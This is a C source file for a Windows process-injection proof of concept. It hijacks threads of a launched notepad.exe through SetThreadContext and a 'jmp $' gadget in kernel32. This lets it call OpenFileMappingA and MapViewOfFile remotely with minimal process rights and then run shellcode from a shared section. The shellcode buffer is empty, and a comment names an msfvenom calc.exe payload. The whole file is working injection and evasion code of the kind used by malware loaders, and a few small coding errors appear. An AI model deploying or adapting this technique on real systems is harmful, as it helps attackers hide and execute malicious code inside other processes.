#include <stdio.h>
#include <Windows.h>
#include<TlHelp32.h>
#define SECTION_NAME "a"

DWORD pid = 0;
ULONG_PTR pfnVirtualAlloc;
ULONG_PTR pfnSleep;
ULONG_PTR pfnOpenFileMappingA;
ULONG_PTR pfnMapViewOfFile;
ULONG_PTR pfnRtlFillMemory;
ULONG_PTR pfnRtlInitializeBitMapEx;
ULONG_PTR pJmpLoop;
HANDLE hProcess;
ULONG_PTR pSign; // "a"

// msfvenom -f raw -o calc.bin -p windows/x64/exec EXITFUNC=thread CMD=calc.exe
const unsigned char shellcode[] = "";

HANDLE GetProcessHandle() {
	HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	PROCESSENTRY32 processEntry;
	processEntry.dwSize = sizeof(PROCESSENTRY32);
	LPCWSTR processName = L"";
	if (Process32First(hSnapshot, &processEntry)) {
		while (_wcsicmp(processName, L"notepad.exe") != 0 || _wcsicmp(processName, L"Notepad.exe") != 0) {
			Process32Next(hSnapshot, &processEntry);
			processName = processEntry.szExeFile;
			pid = processEntry.th32ProcessID;
		}
	}
	
	HANDLE hProcess = OpenProcess(PROCESS_CREATE_THREAD, FALSE, pid);
	return hProcess;
}

ULONG_PTR FindJmpGadget(HMODULE hModuleBase) {
	MEMORY_BASIC_INFORMATION mbi;
	BYTE* baseAddress = (BYTE*)hModuleBase;
	BYTE* currentAddress = baseAddress;
	BYTE pattern[] = { 0xEB, 0xFE };
	ULONG_PTR pJmpLoop = NULL;
	while (VirtualQuery(currentAddress, &mbi, sizeof(mbi))) {
		if (mbi.State == MEM_COMMIT && (mbi.Protect & PAGE_EXECUTE_READ)) {
			BYTE* start = (BYTE*)mbi.BaseAddress;
			BYTE* end = start + mbi.RegionSize;

			for (BYTE* ptr = start; ptr < end - sizeof(pattern) + 1; ptr++) {
				if (ptr[0] == pattern[0] && ptr[1] == pattern[1]) {
					pJmpLoop = (ULONG_PTR)ptr;
					break;
				}
			}

			if (pJmpLoop) break;
		}
		currentAddress = (BYTE*)mbi.BaseAddress + mbi.RegionSize;
	}

	return pJmpLoop;
}

HANDLE GetLoopRemoteThread() {
	HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)pfnSleep, 3000, 0, NULL);
	Sleep(1000);
	CONTEXT ctx1 = { 0 };
	ctx1.ContextFlags = CONTEXT_ALL;
	GetThreadContext(hThread, &ctx1);
	ctx1.Rip = pJmpLoop;
	SetThreadContext(hThread, &ctx1);
	Sleep(2000);
	printf("\t[*] Ok, You have obtained a loop thread: %d\n", GetThreadId(hThread));
	return hThread;
}

// Signature: 61 00
ULONG_PTR FindA00InModule(HMODULE hMod) {
	if (!hMod) return;

	BYTE* base = (BYTE*)hMod;
	IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)base;
	IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
	BYTE* end = base + nt->OptionalHeader.SizeOfImage;
	MEMORY_BASIC_INFORMATION mbi;
	BYTE* cur = base;

	while (cur < end) {
		if (VirtualQuery(cur, &mbi, sizeof(mbi)) != sizeof(mbi))
			break;

		BYTE* regionStart = (BYTE*)mbi.BaseAddress;
		BYTE* regionEnd = regionStart + mbi.RegionSize;
		if (regionStart < base) regionStart = base;
		if (regionEnd > end)    regionEnd = end;
		if (mbi.State == MEM_COMMIT && !(mbi.Protect & PAGE_GUARD) && !(mbi.Protect & PAGE_NOACCESS)) {
			for (BYTE* p = regionStart; p + 1 < regionEnd; p++) {
				if (p[0] == 'a' && p[1] == '\0')
					return p;
			}
		}

		cur = (BYTE*)mbi.BaseAddress + mbi.RegionSize;
	}
}

// A test function to get VirtualAlloc exit code
VOID Test() {
	// Test: Get a remote_loop thread and get 'VirtualAlloc' exit code
	HANDLE hThread_1 = GetLoopRemoteThread(hProcess);
	CONTEXT ctx_1 = { 0 };
	ctx_1.ContextFlags = CONTEXT_ALL;
	GetThreadContext(hThread_1, &ctx_1);
	ctx_1.Rip = (DWORD64)pfnVirtualAlloc;
	ctx_1.Rcx = (DWORD64)NULL;
	ctx_1.Rdx = (DWORD64)0x100000;
	ctx_1.R8 = (DWORD64)(MEM_RESERVE | MEM_COMMIT);
	ctx_1.R9 = (DWORD64)PAGE_EXECUTE_READWRITE;
	DWORD64 pRsp = ctx_1.Rsp;

	// Overwrite return address
	HANDLE hThread_2 = GetLoopRemoteThread(hProcess);
	CONTEXT ctx_2 = { 0 };
	ctx_2.ContextFlags = CONTEXT_ALL;
	GetThreadContext(hThread_2, &ctx_2);
	ctx_2.Rip = pfnRtlInitializeBitMapEx;
	ctx_2.Rcx = (DWORD64)pRsp - 8;
	ctx_2.Rdx = (DWORD64)pJmpLoop;
	ctx_2.R8 = (DWORD64)0;
	SetThreadContext(hThread_2, &ctx_2);

	// Go to VirtualAlloc
	SetThreadContext(hThread_1, &ctx_1);

	// Get VirtualAlloc return value
	Sleep(1000);
	printf("\t[*] Try to get exit code\n");
	GetThreadContext(hThread_1, &ctx_1);
	ULONG_PTR remoteBuffer = ctx_1.Rax;
	printf("\t[*] Remote Buffer: 0x%p\n", (PVOID)remoteBuffer);
}

// OpenFileMappingA(FILE_MAP_ALL_ACCESS, FALSE, pSign)
HANDLE RemoteOpenFileMappingA() {
	HANDLE hThread_1 = GetLoopRemoteThread(hProcess);
	CONTEXT ctx_1 = { 0 };
	ctx_1.ContextFlags = CONTEXT_ALL;
	GetThreadContext(hThread_1, &ctx_1);
	ctx_1.Rip = (DWORD64)pfnOpenFileMappingA;
	ctx_1.Rcx = (DWORD64)FILE_MAP_ALL_ACCESS;
	ctx_1.Rdx = (DWORD64)FALSE;
	ctx_1.R8 = (DWORD64)pSign;
	DWORD64 pRsp = ctx_1.Rsp;

	// Step 1.1: Overwrite return address
	HANDLE hThread_2 = GetLoopRemoteThread(hProcess);
	CONTEXT ctx_2 = { 0 };
	ctx_2.ContextFlags = CONTEXT_ALL;
	GetThreadContext(hThread_2, &ctx_2);
	ctx_2.Rip = pfnRtlInitializeBitMapEx;
	ctx_2.Rcx = (DWORD64)pRsp - 8;
	ctx_2.Rdx = (DWORD64)pJmpLoop; // To Rsp
	ctx_2.R8 = (DWORD64)0; // To Rsp - 8
	SetThreadContext(hThread_2, &ctx_2);

	// Go to OpenFileMappingA	
	Sleep(500); // stable
	SetThreadContext(hThread_1, &ctx_1);

	// Get OpenFileMappingA return value
	Sleep(1000); // stable
	printf("\t[*] Try to get exit code\n");
	GetThreadContext(hThread_1, &ctx_1);
	ULONG_PTR mappingHandle = ctx_1.Rax;
	printf("\t[*] MappingHandle: 0x%p\n", mappingHandle);
	return (HANDLE)mappingHandle;
}

// MapViewOfFile(handle, perm, 0, 0, 0)
LPVOID RemoteMapViewOfFile(HANDLE hFileMappingObject) {
	HANDLE hThread_1 = GetLoopRemoteThread(hProcess);
	CONTEXT ctx_1 = { 0 };
	ctx_1.ContextFlags = CONTEXT_ALL;
	GetThreadContext(hThread_1, &ctx_1);
	ctx_1.Rip = (DWORD64)pfnMapViewOfFile;
	ctx_1.Rcx = (DWORD64)hFileMappingObject;
	ctx_1.Rdx = (DWORD64)FILE_MAP_EXECUTE | FILE_MAP_READ;
	ctx_1.R8 = (DWORD64)0;
	ctx_1.R9 = (DWORD64)0;
	DWORD64 pRsp = ctx_1.Rsp;

	// Step 2.1: Overwrite return address
	HANDLE hThread_2 = GetLoopRemoteThread(hProcess);
	CONTEXT ctx_2 = { 0 };
	ctx_2.ContextFlags = CONTEXT_ALL;
	GetThreadContext(hThread_2, &ctx_2);
	ctx_2.Rip = pfnRtlInitializeBitMapEx;
	ctx_2.Rcx = (DWORD64)pRsp - 8;
	ctx_2.Rdx = (DWORD64)pJmpLoop; // To Rsp
	ctx_2.R8 = (DWORD64)0; // To Rsp - 8
	SetThreadContext(hThread_2, &ctx_2);

	// Step 2.2: Set MapViewOfFile Arg_5
	HANDLE hThread_3 = GetLoopRemoteThread(hProcess);
	CONTEXT ctx_3 = { 0 };
	ctx_3.ContextFlags = CONTEXT_ALL;
	GetThreadContext(hThread_3, &ctx_3);
	ctx_3.Rip = pfnRtlInitializeBitMapEx;
	ctx_3.Rcx = (DWORD64)pRsp + 0x28;
	ctx_3.Rdx = (DWORD64)0; // To pRsp + 0x28 + 0x8
	ctx_3.R8 = (DWORD64)0; // To pRsp + 0x28;
	SetThreadContext(hThread_3, &ctx_3);

	// Go to OpenFileMappingA
	Sleep(500); // stable
	SetThreadContext(hThread_1, &ctx_1);

	// Get MapViewOfFile return value
	Sleep(1000); // stable
	printf("\t[*] Try to get exit code\n");
	GetThreadContext(hThread_1, &ctx_1);
	ULONG_PTR mappedView = ctx_1.Rax;
	printf("\t[*] MappedView: 0x%p\n", (PVOID)mappedView);
	return (LPVOID)mappedView;
}


int main() {
	// To Begin
	system("start notepad.exe");
	Sleep(2000);
	hProcess = GetProcessHandle();
	pJmpLoop = FindJmpGadget(GetModuleHandleA("kernel32.dll"));
	pSign = FindA00InModule(GetModuleHandleA("kernel32.dll"));

	HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
	HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
	if (!hNtdll || !hKernel32) return -1;
	pfnVirtualAlloc = GetProcAddress(hKernel32, "VirtualAlloc");
	pfnSleep = GetProcAddress(hKernel32, "Sleep");
	pfnOpenFileMappingA = GetProcAddress(hKernel32, "OpenFileMappingA");
	pfnMapViewOfFile = GetProcAddress(hKernel32, "MapViewOfFile");
	pfnRtlFillMemory = GetProcAddress(hNtdll, "RtlFillMemory");
	pfnRtlInitializeBitMapEx = GetProcAddress(hNtdll, "RtlInitializeBitMapEx");

	// Create Section and Map Shellcode
	HANDLE hSection = CreateFileMappingA(INVALID_HANDLE_VALUE, NULL, PAGE_EXECUTE_READWRITE, 0, sizeof(shellcode), SECTION_NAME);
	PVOID localView = MapViewOfFile(hSection, FILE_MAP_WRITE, 0, 0, 0);
	memcpy(localView, shellcode, sizeof(shellcode));
	
	printf("[+] To Begin\n");
	printf("\t[*] Open Process: 0x%p\n", hProcess);
	printf("\t[*] Find JmpGadget: 0x%p\n", pJmpLoop);
	printf("\t[*] Mapping SC: 0x%p\n", localView);
	printf("\t[*] Find pSign: 0x%p\n", pSign);

	// Test(); // VirtualAlloc Test

	// Step 1: OpenFileMappingA(FILE_MAP_ALL_ACCESS, FALSE, pSign)
	printf("\n[*] Step 1: OpenFileMappingA(FILE_MAP_ALL_ACCESS, FALSE, pSign)\n");
	HANDLE mappingHandle = RemoteOpenFileMappingA();
	if (!mappingHandle) {
		printf("[-] Failed to open file mapping.\n");
		return 1;
	}

	// Step 2: MapViewOfFile(handle, perm, 0, 0, 0)
	printf("\n[*] Step 2: MapViewOfFile(handle, perm, 0, 0, 0)\n");
	LPVOID mappedView = RemoteMapViewOfFile(mappingHandle);
	if (!mappedView) {
		printf("[-] Failed to map view of file.\n");
		return 1;
	}

	// Step 3: CreateRemoteThread to execute shellcode
	printf("\n[*] Step 3: CreateRemoteThread to execute shellcode\n");
	HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)mappedView, NULL, 0, NULL);
	printf("\t[+] Shellcode injected! Remote Thread ID: %d\n", GetThreadId(hThread));

	system("pause");
	return 0;
}